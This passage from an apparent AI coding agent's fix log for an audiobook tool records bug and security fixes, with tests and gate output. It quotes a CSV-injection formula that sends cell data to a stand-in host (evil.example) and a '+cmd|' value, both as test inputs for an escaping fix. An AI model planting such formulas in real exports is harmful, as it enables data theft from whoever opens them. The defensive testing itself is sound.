`ruff check --statistics` on the two changed files reports nothing. The whole tree shows 1046 E501
against the 1132 baseline.

### Needs decision

- Nothing blocks the fix. One thing for the owner to know: the "wrapper already names the book" check
  is a judgement call, to avoid inventing a series. A wrapper that only partly names the book
  (`Dune Saga/Dune Part 1/2`) still guesses from the wrapper, as before. Tell me if you want the stem
  used there too.
- Pre-existing and not changed here: a **shared** bucket whose wrapper is the book folder
  (`Frank Herbert/Dune/{Dune Part 1, Dune Part 2, Extras}`) guesses from `Frank Herbert/Dune/Dune`,
  which `_guess` reads as series "Dune". The lone version of that layout keeps the old guess (no
  series). The same rule could be applied to shared buckets, but that would move existing shared
  guesses, so it is left for the owner.

## 2026-12-24-support-13 — MED TEST — Delete coverage misses a legacy row with a separately tracked nested book

Target `pass/wq-2026-12-24-support-13` in `/opt/data/wt-wq-2026-12-24-support-13`, base `d75bf37`,
fix commit `cc2bfb8`. Source `review-2026-12-24-support-08b374b.md`.

### The problem, at base

A legacy row has no recorded source inventory. For such a row, `_current_source_ownership`
(`audiobind/web.py`) checked only that the row's path is itself a discovered unit:
`any(other.rel_path == unit_state.path for other in others)`. A folder with audio of its own is a unit,
but a child folder with audio is a **second** unit. `discover_units` on `Author/Book/01.mp3` +
`Author/Book/Novella/0{1,2}.mp3` returns `Author/Book` and `Author/Book/Novella`. The check passed, the
target became the whole `Author/Book` folder, and confirming the delete removed Novella's audio and
left its row behind. The legacy test `test_p0_11` relied on this: its `disc/02.mp3` is itself a unit
(`Author/Book/disc`), and the test expected `3 files` to go.

### What changed

- `audiobind/web.py` `_current_source_ownership`: after the existing check, it refuses
  (`blocked: "that folder also holds audio belonging to other books"`) when any **other** discovered
  unit owns a file at or below the target. The delete dialog then reads "That folder also holds other
  books, so Audiobind will not delete it." Both executor call sites (dialog-time and under-lock
  re-take) already turn `blocked` into a 409, so nothing is staged or removed. The same rule also covers
  a legacy `Book` row whose `Book/Disc N` folders are grouped as `Book//#parts`.
- `tests/test_p0_delete.py`: new `test_support13_legacy_row_refuses_when_a_nested_folder_is_another_book`.
  It has two rows (`Author/Book` and `Author/Book/Novella`, both legacy). It asserts the dialog does not
  promise "will delete everything" and does name other books. It asserts the confirm is a 409 naming
  other books, all three audio files survive, and both rows survive. Then it deletes Novella (200) and
  the parent (200), to show the refusal is not too broad.
- `test_p0_11`'s fixture: its nested folder now holds `extras/booklet.pdf` instead of `disc/02.mp3`, so
  it still proves a legacy delete takes nested contents (`3 files`) without depending on the bug.

### Fail before, pass after

At base `d75bf37`, with the new test added and web.py unchanged:

```
FAIL: test_support13_legacy_row_refuses_when_a_nested_folder_is_another_book
AssertionError: 'will delete everything' unexpectedly found in 'This permanently deletes Author/Book:
your files go with it. Audiobind will delete everything in Author/Book: 3 files, under 1 MB. There is
no converted copy to remove. This cannot be undone.'
Ran 11 tests in 5.895s
FAILED (failures=1)
```

After `cc2bfb8`:

```
python3 -m unittest tests.test_p0_delete tests.test_shared_parent -q
Ran 24 tests in 8.160s
OK
python3 -m unittest tests.test_audit_top5_render_walks tests.test_audit_p7_preflight -q
Ran 12 tests in 4.667s
OK
```

### Gate, at `cc2bfb8`

```
python3 -m unittest discover -s tests -q
Ran 4891 tests in 1083.013s
OK
[exited with code 0]

VERIFY_PORT=18099 python3 docs/verify-page.py   (VERIFY_PORT set in-process via runpy)
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source
FAILURES: none

ruff check --select E9,F63,F7,F82 .   (ruff is off PATH; run through python3 -I /tmp/wq-2026-12-24-support-13_ruff.py,
                                       which subprocess-runs ruff with cwd=worktree)
ruff: ruff 0.17.4
All checks passed!
exit 0
```

Not run: `tests.matchbench`, because matching, tiering and unit selection are unchanged (the fix only
reads `discover_units`).

### Needs decision

- Nothing blocks the fix. One behaviour change for the owner to know about: a legacy row whose
  folder contains another tracked book can no longer be deleted whole. The owner has to delete the
  nested book first (the new test shows this order works) or re-check the parent.

## 2026-12-24-support-12 — MED TEST — The nested-playlist test passes when the join produces no audio

Target `pass/wq-2026-12-24-support-12` in `/opt/data/wt-wq-2026-12-24-support-12`, base `f8ed5f5`,
fix commit `c27c755`. Source `review-2026-12-24-support-08b374b.md`. Test-only change, no product code touched.

### The problem, at base

`NestedPlaylistTests.test_join_does_not_read_through_a_nested_playlist` ran the concat join and
discarded the `subprocess.run` result. Its only check was `probe.probe(joined).duration < 10.0`.
`probe.probe` returns `Probe()` (duration `0.0`) when ffprobe fails or the file is missing
(`audiobind/probe.py:108-109`). So a join that wrote nothing, wrote garbage, or held no audio passed
exactly like the correct 2-second join.

What the join really does on this host (observed before editing): ffmpeg exits **0**, stderr reads
`[concat] Format not on whitelist 'mp3,mov,aac,flac,ogg,wav,asf,matroska'` /
`Impossible to open '<book>/02.mp3'`, and `joined.wav` probes at `2.0 s` (pcm_s16le, 44100, mono).
The refusal comes from the per-entry `option format_whitelist` line (`encode.CONCAT_FILE_OPTION`).

### What changed

`tests/test_ffmpeg_hardening.py`, that one test:
- It captures the join's result (`text=True`).
- **Intended rejection:** stderr must contain `not on whitelist` **and** the crafted entry's path
  (`str(self.crafted)`), so the test proves that 02.mp3 itself was refused and not just left unread.
- **Surviving output:** when ffmpeg exits 0 or `joined.wav` exists, it must probe at `2.0 ± 0.2 s`,
  the legitimate 01.mp3 only. The old bound (`< 10 s`) accepted 0 s; the new one rejects both 0 s
  (nothing read) and 32 s (the outside track leaked). The exit code itself is not asserted: ffmpeg
  ends the input at the refused entry, and whether it then exits 0 varies by build. A non-zero exit
  that leaves no file still has to show the refusal in stderr.

### Fail before, pass after

`/tmp/wq-2026-12-24-support-12_sabotage.py` runs the test unchanged except that the join step is
sabotaged. `control` is the real join.

Base test (`f8ed5f5`): every sabotage **passes**, which is the defect:

```
control            pass
no-output          pass
unreadable-output  pass
no-real-track      pass
```

Fixed test (`c27c755`): every sabotage fails. The last two keep the real join, refusal included,
and then remove or blank its output, so the duration check is shown to work by itself:

```
control            pass
no-output          FAIL  AssertionError: 'not on whitelist' not found in ''
unreadable-output  FAIL  AssertionError: 'not on whitelist' not found in ''
no-real-track      FAIL  AssertionError: 'not on whitelist' not found in "[in#0 @ ...] Impossible to open '.../library/Author/Book/01.mp3' ..."
refused-then-lost  FAIL  AssertionError: 0.0 != 2.0 within 0.2 delta (2.0 difference) : the join is not just 01.mp3 (exit 0)
refused-then-blank FAIL  AssertionError: 0.0 != 2.0 within 0.2 delta (2.0 difference) : the join is not just 01.mp3 (exit 0)
```

`python3 -m unittest tests.test_ffmpeg_hardening -q` → `Ran 22 tests in 0.937s` / `OK`.

### Gate (at `c27c755`)

`/tmp/wq-2026-12-24-support-12-gate.py`, the brief's three commands in order (VERIFY_PORT=18099 set
in the child env), log `/tmp/wq-2026-12-24-support-12-gate.log`:

```
===== unittest: python3 -m unittest discover -s tests -q
Ran 4890 tests in 1077.853s

OK
===== unittest exit=0 elapsed=1079s
===== verify-page: python3 docs/verify-page.py
FAILURES: none
===== verify-page exit=0 elapsed=2s
===== ruff: ruff check --select E9,F63,F7,F82 .
All checks passed!
===== ruff exit=0 elapsed=0s
GATE-DONE rc=[0, 0, 0]
```

Ruff drift on the touched file, full configured rule set (ruff 0.17.4), base vs head:
`1 E501 line-too-long` both times. No new findings.

The match bench was not run on its own: this change cannot move a match. Its gate runs inside the
suite and printed `GATE: PASS` (0 decision changes, 0 regressions).

### Needs decision

None.

## 2026-12-24-support-11 — MED SECURITY — Audit CSV exports untrusted spreadsheet formulas

Target `pass/wq-2026-12-24-support-11` in `/opt/data/wt-wq-2026-12-24-support-11`, base `06928d1`,
fix commit `ad4889e`. Source `review-2026-12-24-support-08b374b.md`.

### The problem, at base

`cli.cmd_audit` built each row from `unit.rel_path`, the path guesses and catalogue text (title, authors,
narrators, notes), then called `writer.writerows(rows)` unchanged. A folder named
`=HYPERLINK("http://evil.example/?"&A1,"click")` went into `/config/audit.csv` as written. CSV quoting
keeps the cell boundary but does not stop a spreadsheet from evaluating the formula when the operator
opens the report.

### What changed

- `audiobind/cli.py`: new `_spreadsheet_safe(value)`, applied to every cell at the `writerows` call
  (the export boundary). The row dicts are not changed, so the confidence summary printed after the
  export is unaffected. A **text** cell gets a leading `'` when it starts with `=`, `+`, `-`, `@`, tab,
  CR or LF (the OWASP CSV-injection set), or when one of those characters comes right after leading
  spaces (an import with "trim spaces" would otherwise expose it). Numbers (`score`, `margin`, `hours`,
  `parts`, `files`, `match_hours`) are not strings and are written unchanged, so a negative `margin`
  stays `-0.05` and not `'-0.05`.
- `docs/using.md` CLI section: one paragraph on the escaping.
- `audit.csv` is the only CSV writer in `audiobind/` (checked with `grep csv.writer|DictWriter`).

Tests: new `tests/test_audit_csv_formula.py`, 2 tests. Both run `cli.cmd_audit` end to end with
`discover_units` and `audit_unit` stubbed, then read the real `audit.csv` back with `csv.DictReader`.
- `test_formula_leading_text_is_neutralised`: an `=HYPERLINK` rel_path, a `+cmd|…` author guess, an
  `  =1+1` title guess, `@SUM` match title, `-2+3` author and a `\t=1+1` note all come back prefixed.
  No text column opens with a formula character.
- `test_plain_text_and_numbers_unchanged`: plain text is not touched, and `margin -0.05`, `score 0.42`
  and `hours 10.25` stay numbers.

**Fail before, pass after.** With the fix commit's `audiobind/cli.py` set aside (temporary tagged stash
of only that file, applied back and dropped afterwards), the new file fails:

```
FAIL: test_formula_leading_text_is_neutralised (tests.test_audit_csv_formula.TestAuditCsvFormula.test_formula_leading_text_is_neutralised)
AssertionError: '=HYPERLINK("http://evil.example/?"&A1,"click")' != '\'=HYPERLINK("http://evil.example/?"&A1,"click")'
Ran 2 tests in 0.005s
FAILED (failures=1)
```

With the fix: `Ran 2 tests in 0.004s` / `OK`. The second test is a control and passes both ways.

### Gate (at `ad4889e`)

**Run 1** (`/tmp/wq-2026-12-24-support-11-gate.py`, the brief's three commands in order):

```
===== unittest exit=-11 elapsed=144s          <- SIGSEGV, no "Ran" line
FAILURES: none
===== verify-page exit=0 elapsed=2s            (VERIFY_PORT=18099)
All checks passed!
===== ruff exit=0 elapsed=0s                   (ruff 0.17.4, --select E9,F63,F7,F82)
GATE-DONE rc=[-11, 0, 0]
```

The unittest step segfaulted. Its log ended with `test_audit_p6_apikeys` credential-refusal lines. That
is the same place the known intermittent SIGSEGV hit on 2026-12-20 (ux-1) and 2026-12-21 (core-2), at
the threaded `test_audit_p7_discover` worker tests that run next. This change touches only
`cmd_audit` and a new test module, and neither starts a thread. That made it a reconciled diagnostic
rerun with faulthandler, not a blind retry.

**Run 2**: `python3 -X faulthandler -m unittest discover -s tests -v` on the same commit:

```
HEAD ad4889e
exit 0; 5759 lines
Ran 4890 tests in 1103.188s
OK
```

Both new tests are in that run (`test_formula_leading_text_is_neutralised ... ok`,
`test_plain_text_and_numbers_unchanged ... ok`). The verify-page and ruff results above are from the
same commit.

Full lint compared with the base (`briefs/tools/ruff_stats_s5.py --base=HEAD`, before the commit): the
same counts on every rule. After wrapping one long test line, E501 is 1046 on both.

### Needs decision

- **Intermittent suite SIGSEGV (third occurrence).** It recurred on a third branch, in the same place,
  and the faulthandler rerun passed again, so there is still no traceback. It is not caused by this
  finding, but it is not fixed either. Owner: decide whether to make `-X faulthandler` the default in
  the gate so the next crash leaves a traceback.
- **Escaping choice.** Cells get a `'` prefix and are not dropped or rejected, so a folder genuinely
  named `-ism` shows as `'-ism` in `audit.csv`. Nothing in the repo reads `audit.csv` back. If some
  downstream tool parses it, it now sees the `'` prefix.

## 2026-12-24-support-10 — MED BUG — An unreadable library root looks like a successful empty scan

Target `pass/wq-2026-12-24-support-10` in `/opt/data/wt-wq-2026-12-24-support-10`, base `7ce626e`,
fix commit `5f1b2b0`. Source `review-2026-12-24-support-08b374b.md`.

### The problem, at base

- `Config.preflight()` checked only `library_root.exists()`. A regular file at `LIBRARY_ROOT`, or a folder
  the container user cannot list, passed startup.
- `units.discover()` already turned walk errors on *subfolders* into unreadable leaves (support-2), but
  `walk_error` dropped any error whose `filename` was the root itself. `os.walk` on a file, on a missing
  path, or on an unlistable folder therefore returned `[]`. `scan_once` logged `scan: 0 unit(s) on disk` and
  finished the run as a normal, empty scan.
- A subfolder that could not be listed and belonged to no part set dropped out of the scan with no log line.

### What changed

- `audiobind/config.py` `preflight()`: after the existing "does not exist" check, startup now refuses
  (a) a root that is not a directory (`library root X is not a directory`) and (b) a root that
  `os.scandir` cannot open (`library root X cannot be read - check the mount and that PUID/PGID may list
  it (<OSError>)`). Both checks run before any directory is created.
- `audiobind/units.py` `discover()`: a walk error on the root (or one with no filename) raises
  `OSError(errno, "library root cannot be listed: <reason>", root)`. It is no longer swallowed.
  Each subfolder walk error is also logged as `scan: cannot list <path> (<reason>) - nothing inside it was
  scanned`, and the unreadable leaf from support-2 is still added.
  Callers already handle the new `OSError`:
  - the daemon loop catches `Exception` and logs `scan failed` with the path, so the run is never recorded
    as finished;
  - the web delete check catches `OSError` and blocks the delete;
  - `ingest.discover()` catches `OSError` and skips the watch folder for this scan, so an unreadable
    INGEST_DIR still does not stop library conversion;
  - the CLI runs preflight first.
- `docs/configuration.md` `LIBRARY_ROOT` row: documents both behaviours.

Tests: new `tests/test_support10_unreadable_root.py`, 9 tests. Two of them use a real `chmod 0` and are
skipped under uid 0; this sandbox runs as uid 98, so they ran.
- Preflight: a regular file is rejected, an unlistable folder is rejected, and a readable folder passes.
  The rejections leave output, state and work uncreated.
- discover: a file root raises with `filename == root`. So do a missing root and an unlistable root. An
  unlistable subfolder is logged with its path and the readable book is still found. An empty readable
  root still gives `[]`. A file as ingest root still gives `[]`.

**Fail before, pass after.** With the fix commit's `audiobind/` swapped back to base
(`git checkout HEAD~1 -- audiobind`), the new file fails 6 of 9:

```
FAIL: test_a_missing_root_raises
FAIL: test_a_regular_file_root_raises_with_its_path
FAIL: test_an_unlistable_root_raises_with_its_path
FAIL: test_an_unlistable_subfolder_is_logged_with_its_path
FAIL: test_a_regular_file_is_rejected
FAIL: test_an_unlistable_folder_is_rejected
Ran 9 tests in 0.020s
FAILED (failures=6)
```

The other 3 are controls that pass both ways. With the fix: `Ran 32 tests ... OK` across the new file,
`test_config_preflight` and `test_support2_incomplete_listing`.

### Gate (run on `5f1b2b0`)

`python3 -m unittest discover -s tests -q` (tail):

```
----------------------------------------------------------------------
Ran 4888 tests in 1084.598s

OK
```

`VERIFY_PORT=18099 python3 docs/verify-page.py` (run in-process via runpy with `VERIFY_PORT=18099`), tail:

```
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
```

`ruff check --select E9,F63,F7,F82 .` (ruff 0.17.4, run through a runner script because ruff is off PATH):

```
All checks passed!
exit 0
```

Full `ruff check . --statistics` compared with base `7ce626e` via a small counting script: the two
sides are identical. Both have 1140 findings in total, 1046 E501, 26 I001, 20 F401, 16 B905, 4 F541 and
0 invalid-syntax, so the change adds no new findings.

`python3 -m tests.matchbench` was not run. The change touches no matching, tiering or unit selection: a
readable root yields the same leaves as before, and the bench never calls `discover()` anyway.

### Needs decision

None. One note: a scan that fails this way leaves its `runs` row unfinished, the same as any other
exception in `scan_once`. The status page reads `last_run(finished_only=True)`, so "last scan" keeps
showing the previous completed scan rather than a fresh zero.

# Previous pass — pass/wq-2026-12-23-matching-9

## 2026-12-23-matching-9 — MED DATA — Failed pagination produces a falsely complete series listing

Target `pass/wq-2026-12-23-matching-9` in `/opt/data/wt-wq-2026-12-23-matching-9`, base `449212c`,
fix commit `e2af60c`. Source `review-2026-12-23-matching-339f9b7.md`.

### The problem, at base

`series.fetch_series()` walks up to `SERIES_MAX_PAGES` pages of `catalog.series_products()`. When a page
after the first returned `None` (request failed) the loop did `break` and built a listing from the pages it
had. `refresh_one()` could not tell that apart from a complete answer. It stored it as `ok=True` with no
`last_error`, so it got the 24 h `TTL_OK_SECONDS`, and it **replaced** the previous complete listing. Any
book from the lost pages dropped out of "missing", out of the rail badge, and out of **Want all missing**.

### What changed

- `audiobind/series.py` `fetch_series()`: a failed page after page 0 returns `{"incomplete": True}`,
  which is a marker with no `entries`. No listing is built from a cut-short walk, and the author-less
  fallback query is skipped. A failure on page 0 still returns `None`. An empty answer still returns `{}`.
- `audiobind/series.py` `refresh_one()`: a result marked incomplete is never stored as a listing. It goes
  down the existing failure path with `reason = "incomplete"`:
  - With a previous `ok` listing, that listing is kept unchanged and gets `last_error="incomplete"`.
    `is_stale()` then uses `TTL_FAIL_SECONDS` (2 h), and the card says "the last check failed, so this is
    the earlier listing".
  - With no previous listing, the record is stored as `ok=False, {"reason": "incomplete"}`.
    `source_of()` maps it to `SOURCE_UNREACHABLE`, so no total is invented.
- `docs/using.md` (Series section): says that a lookup failing partway through counts as a failed lookup.

Tests, in `tests/test_series.py` `TestCatalogListing`:
- `test_a_later_page_failing_is_incomplete_not_a_short_listing`: page 0 is full (50) and page 1 is `None`.
  The result is `{"incomplete": True}`, with 2 calls and no fallback.
- `test_an_incomplete_refresh_keeps_the_last_complete_listing`: runs through `refresh_one` against the
  real `catalog.series_products` seam. The stored 5-entry listing survives (it is not replaced by 50
  entries), `last_error == "incomplete"`, and it is stale after the failure TTL. A series with no previous
  listing stores `ok=False` / `incomplete` / source `unreachable`.

**Both fail at base**: I set `audiobind/series.py` back to `449212c` with the new tests still in place.
Result: `Ran 47 tests … FAILED (failures=2)`, and those two tests were the failures. After the fix:
`Ran 47 tests … OK`. `tests.test_series_completion`, `test_series_slots` and `test_series_edition`
are also OK.

Match bench: not run. `tests/matchbench` never imports `series` (the only hit is a dict key in
`random200.py`), and nothing in matching, tiering or unit selection changed.

### Gate (run on `e2af60c`, tree otherwise clean)

```
$ python3 -m unittest discover -s tests -q
Ran 4873 tests in 1112.748s

OK
[exit 0]

$ VERIFY_PORT=18099 python3 docs/verify-page.py
FAILURES: none
[exit 0]

$ ruff check --select E9,F63,F7,F82 .
All checks passed!
[exit 0]
```

(The suite's stderr has 7 `Traceback` blocks. They come from tests that exercise error paths and log
them. The run ends `OK`.)

`ruff check . --statistics` (`briefs/tools/ruff_stats_s5.py --base=449212c`) is identical at HEAD and
base: 1140 findings, 1046 E501, 26 I001, 20 F401, 16 B905, 4 F541, 0 invalid-syntax. No new findings.

### Needs decision

- **The page cap still truncates quietly.** If all `SERIES_MAX_PAGES` (4 × 50) pages come back full, the
  walk stops there and the listing is treated as complete. That is deliberate design (the keyword search
  returns unrelated products as well), so I did not change it. Whether a full last page should also count
  as `incomplete` is the owner's call.
- **A failed fallback reads as "not found".** The author-less fallback in `fetch_series()` treats a failed
  request (`None`) the same as "no such series" (`{}` → `not_found`). If there is a previous listing it is
  kept either way. Without one, a network failure on the fallback is labelled **Unlisted on Audible**
  instead of unreachable. This was already the case before this change and is outside this finding.

## 2026-12-23-matching-8 — MED BUG — Catalogue searches ignore the configured Audible region

Target `pass/wq-2026-12-23-matching-8` in `/opt/data/wt-wq-2026-12-23-matching-8`, base `22d57ea`,
fix commit `5927f66`. Source `review-2026-12-23-matching-339f9b7.md`.

### The problem, at base

`catalog.AUDIBLE` was hard-coded to `https://api.audible.com/1.0/catalog/products`. `search()`
(matching), `query()` (Discover), `series_products()` (series shelves) and `product_images()` (cover
fallback) all used it. Meanwhile `book()`/`chapters()` sent `?region=<effective region>` to Audnex. With
the region set to `uk`/`ca`/`au`/`de`, candidates therefore came from the US store while their metadata
came from the regional one, and editions sold only in the regional store were never offered.

### What changed

- `audiobind/catalog.py`: there is now one catalogue base per store in `AUDIBLE_STORES`, keyed like the
  `region` setting: us→`.com`, uk→`.co.uk`, ca→`.ca`, au→`.com.au`, de→`.de`, plus fr/it/es/in/jp for an
  env value outside the Settings choices. `audible_base()` resolves the base from
  `effective_val("region")`, the same value `_book_url()` sends to Audnex. All four catalogue calls use
  it. `_validate_payload()` recognises every regional base, so a regional response is validated exactly
  like a US one (`_audible_store()`). The US URL is byte-identical to before, so the matchbench and
  random200 snapshots still replay. `AUDIBLE` stays as the US constant the bench keys on.
- `audiobind/discover.py`: corrected the `search()` docstring, which named `api.audible.com`.
- `docs/configuration.md`: the `REGION` row now says that searches use that store's catalogue.

Live check before coding (read-only, one `title=dune&num_results=1` GET per host, 2026-12-24): every
host answered 200 with different results. com 2700 results (`B002V8H660`); co.uk 2972; ca 38157;
com.au 2550; de 5291 (`3837153568` "Dune"). The fr/it/es/in/jp hosts were **not** probed.

Test `tests/test_catalog_region.py` (6 tests): every catalogue call follows a saved region and the env
region. The US default is unchanged. Search and Audnex agree on the store. An unknown region keeps the
US store. Regional payloads are validated. **Fails at base** (run on a `git archive` of `22d57ea` with
the new test copied in): `FAILED (failures=17, errors=3)`. Every `uk/de/au/ca × search/query/
series_products/product_images` subtest went to `api.audible.com`, and the rest failed because
`audible_base` did not exist. Passes after the fix.

### Gate (run on `5927f66`, tree otherwise clean)

```
$ python3 -m unittest discover -s tests -q
Ran 4871 tests in 1087.344s

OK
[exit 0]

$ VERIFY_PORT=18099 python3 docs/verify-page.py
FAILURES: none
[exit 0]

$ ruff check --select E9,F63,F7,F82 .
All checks passed!
[exit 0]

$ python3 -m tests.matchbench
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
  search cost       439 catalog searches per run (baseline 439), 0 row(s) moved - score-only, never fails the gate
GATE: PASS
[exit 0]
```

verify-page also printed the usual `watcher test (tracker) failed: AssertionError` line on stderr. That
is the deliberate failure test, recorded in earlier entries. Full `ruff check --statistics`: 1046 E501,
26 I001, 20 F401, 16 B905, all other rules ≤15, and 0 invalid-syntax. The three changed files add no
findings. The two E501 lines in `discover.py` (356, 960) are older lines this pass did not touch.

### Needs decision

- **Unknown region falls back to US.** An env `REGION` with no known store, such as a typo, still
  searches api.audible.com, as before this fix, while Audnex gets the raw value. The other option is to
  refuse it or warn in Settings. That is a product choice, so it is left as is.
- **Live-library effect.** On a non-US instance, the next matches will be scored against that store's
  catalogue, so candidates can change. The bench only covers `us`. No non-US replay corpus exists to
  measure the effect, and the live instance's region was not checked from the sandbox.
- This is not the multi-region fallback search in `docs/backlog.md` item 1. It is still one store per
  instance.

## 2026-12-23-matching-7 — MED DATA — Unrelated series with identical names are merged into one listing

Target `pass/wq-2026-12-23-matching-7` in `/opt/data/wt-wq-2026-12-23-matching-7`, base `0733f9e`,
fix commit `2595ab0`. Source `review-2026-12-23-matching-339f9b7.md`.

### The problem, at base

`series.pick_series()` voted for one series ASIN (`series_asin`), then accepted entries from every
series ASIN in `votes`, meaning every listing whose title had the same `series_key`. A second,
unrelated "Jack Reacher" listing (a different series ASIN that shares no product) could therefore fill a
numbered slot, because `prefer_entry` gives it the slot when its recording is longer. It could also add
numbers of its own. The listing still reported the winner's `series_asin`.

### What changed

- `audiobind/series.py`: the new `_equivalent_listings(products, series_asin, titles)` returns the
  series ASINs that may contribute entries: the winner, plus any same-key listing with independent
  evidence that it is the same series. It qualifies if (a) a product is filed in both it and an
  already-accepted listing, or (b) its title equals an accepted listing's title apart from a trailing
  edition tag (`The Camel Club (abridged)` vs `The Camel Club`; `_edition_variant`). Joins chain. An
  identical name alone is not evidence. The entry loop now filters on that set instead of `votes`.
  Voting is unchanged. The edition-tag regex `series_key` already used is now the shared
  `_EDITION_TAG_RE` (same pattern).
- `docs/using.md` (Series tab): a paragraph on how same-named Audible series are handled.

Tests in `tests/test_series.py::TestCatalogListing`:

1. `test_an_unrelated_series_with_the_same_name_contributes_no_entries`: the other listing has a longer
   book 1 (900 min vs 600) and its own book 3. **Fails at base**:
   `['B0000000O1', 'B0000000J2', 'B0000000O3'] != ['B0000000J1', 'B0000000J2']`. Slot 1 went to the
   other series and its book 3 was added. Passes after the fix.
2. `test_a_listing_sharing_a_product_with_the_winner_still_contributes`: a duplicate listing linked by a
   co-filed product still adds its book 3. This one passes both before and after, as a guard against
   over-filtering.

The existing Camel Club edition tests (`tests/test_series_edition.py`) cover the edition-tag path. That
includes `test_abridged_only_listing_contributes_numbered_slots`, where the `(abridged)` listing shares
no product with the plain one. They pass unchanged. All four series test files: `Ran 105 tests — OK`.

### Gate (run on `2595ab0`, tree otherwise clean)

```
$ python3 -m unittest discover -s tests -q
Ran 4865 tests in 1186.997s

OK
[exit 0]

$ VERIFY_PORT=18099 python3 docs/verify-page.py
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
[exit 0]

$ ruff check --select E9,F63,F7,F82 .
All checks passed!
[exit 0]

$ python3 -m tests.matchbench
  baseline          0 decision change(s), 0 regression(s), 0 score-only drift, 0 new wrong pick(s)
  search cost       439 catalog searches per run (baseline 439), 0 row(s) moved - score-only, never fails the gate

GATE: PASS
[exit 0]
```

Runner: `/opt/data/briefs/tools/wq-2026-12-23-matching-7_gate.py`. The brief's three commands run in
order, plus matchbench, which this change doesn't strictly need: series listings are not matching,
tiering or unit selection. The full `ruff check . --statistics` (via
`briefs/tools/ruff_stats_s5.py --base=HEAD`, before the fix was committed) reported `Found 1140 errors` for
both the edited worktree and the base; the per-rule rows I saw for both were the same.

### Needs decision

- **Same-author duplicate listings with identical names.** If Audible ever files one series under two
  ASINs with exactly the same title and no product in both, the losing listing's books no longer
  appear. Before this fix they did. Treating a shared author (`authors` is in the response) as
  equivalence evidence would bring them back, but the primary search is already filtered by author, so
  that would mostly reopen this finding. Left out; owner's call.
- **The vote ignores author.** On the author-less fallback search (`fetch_series` with `author=""`), the
  wrong author's same-named series can still win the vote outright. That is a separate issue from this
  finding and is not changed here.

---

## 2026-12-23-matching-6 — MED SECURITY — Hardcover bearer credentials can escape through redirects

Target `pass/wq-2026-12-23-matching-6` in `/opt/data/wt-wq-2026-12-23-matching-6`, base `3824d1b`,
fix commit `a23c74d`. Source `review-2026-12-23-matching-339f9b7.md`.

### The problem, at base

`hardcover._transport()` sent every GraphQL POST with `authorization: Bearer <token>` through
`urllib.request.urlopen()`. urllib's default `HTTPRedirectHandler` copies ordinary request headers,
Authorization included, onto whatever URL a 301/302/303 names, on any host. A local reproduction (the
new test, run before the fix) showed the token arriving at a second origin as
`('GET', '/steal', 'Bearer HC-REDIRECT-SECRET-0987654321')` for each of 301, 302 and 303.

### What changed

- `audiobind/hardcover.py`: a module `_opener = urllib.request.build_opener(SameOriginRedirects)`, the
  handler from `audiobind/http_redirect.py` that `absscan.py` and `catalog.py` already use. `_transport()`
  opens through it instead of `urlopen()`. A redirect off API_URL's origin (scheme, host or port changed)
  raises `CrossOriginRedirect` before any second request goes out. That class is an `HTTPError`, so the
  existing `except urllib.error.HTTPError` returns its status, and `_graphql()` turns it into an ordinary
  `BadAnswer` ("Hardcover answered HTTP 302"). No traceback reaches a scan. A same-origin redirect is
  still followed.
- No other code sends the Hardcover token. `grep -rn "Bearer\|hardcover.app" audiobind/` turns up only
  `_transport`, plus `absscan.py`, which already uses the same handler (AUDIT-TOP5-4).

`tests/test_hardcover_redirect.py` (new, 2 tests, two local `ThreadingHTTPServer`s on different ports,
with `hardcover.API_URL` patched to point at the first):

1. A cross-origin 301/302/303 never reaches the other origin, through either `_transport` or `_graphql`.
   `_graphql` raises `BadAnswer`. **Fails at base** (3 subtest failures, token seen on the other origin).
2. A same-origin 302 is followed, and the first request carried the bearer header.

Before the fix: `Ran 2 tests in 1.523s — FAILED (failures=3)`. After the fix, with the existing
`tests.test_hardcover`: `Ran 49 tests in 4.782s — OK`.

### Gate (run on `a23c74d`, tree otherwise clean)

```
$ python3 -m unittest discover -s tests -q
Ran 4863 tests in 1236.516s
OK
[exit 0]

$ VERIFY_PORT=18099 python3 docs/verify-page.py
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
[exit 0]

$ ruff check --select E9,F63,F7,F82 .
NOT RUN: ruff is not installed in this sandbox (`which ruff` empty, `python3 -m ruff`: No module named ruff)
```

ruff substitute for the E9 part only: `ast.parse` over all 372 tracked `.py` files found 0 syntax errors.
Both changed files also parse with `feature_version=(3, 10)`. F63/F7/F82 were not checked. The change
adds one import and swaps one call, and the full suite imports and runs both files.

`python3 -m tests.matchbench` was not run, because no matching, tiering or unit-selection code changed.
Hardcover is evidence-only, and nothing in `matching` imports it.

### Needs decision

- **ruff gate not run.** Run `ruff check --select E9,F63,F7,F82 .` on `a23c74d` somewhere ruff is
  installed before merging.

---

## 2026-12-23-matching-15 — MED BUG — Drift detection misses deleted multipart buckets

Target `pass/wq-2026-12-23-matching-15` in `/opt/data/wt-wq-2026-12-23-matching-15`, base `aeb6bd9`,
fix commit `9bb4e42`. Source `review-2026-12-23-matching-339f9b7.md`. `audiobind/drift.py` was
unchanged between the review sha `339f9b7` and base, so the cited line was still live.

### The problem, at base

`drift.source_exists()` treated a grouped key `<parent>//#<bucket>` as present whenever the shared
parent existed: `return exists(root / split_unit_key(key)[0])`. Take `Shelf/Alpha Part 1`, `Alpha Part 2`,
`Beta Part 1` and `Beta Part 2`. If both Alpha folders are deleted, `Shelf` is still there, so
`audiobind library drift` never listed Alpha under missing sources. The same happened for buckets at the
library root (loose `Alpha Part 1.mp3` files), for a parent holding audio of its own, and for ingest
buckets inside a torrent folder.

### What changed

- `audiobind/units.py`: new `bucket_present(root, ignore, rel, *, loose=True) -> bool | None`, plus a
  helper `_leaf_bucket_keys()`. It reaches the parent the way discover() does (`_walked_dir`), lists the
  parent once and each sub-folder in it once, and checks whether any leaf directly under the parent
  carries the stored bucket key. The key is computed with group()'s own `_bucket_id` / `_bucket_keys`,
  including the pre-non-Latin spelling. It returns:
  - **True** if a leaf matches. The book is not listed missing when only some of its parts are gone.
    It is also not listed when it is now the only bucket in its parent and has been re-keyed alone,
    because its files are still there.
  - **False** if the parent was listed and nothing matches.
  - **None** if it cannot tell: the walk never reaches the parent, or the parent or a matching entry
    could not be read.
  Leaves without a part marker are ignored, because group() never puts one in a shared bucket. Without
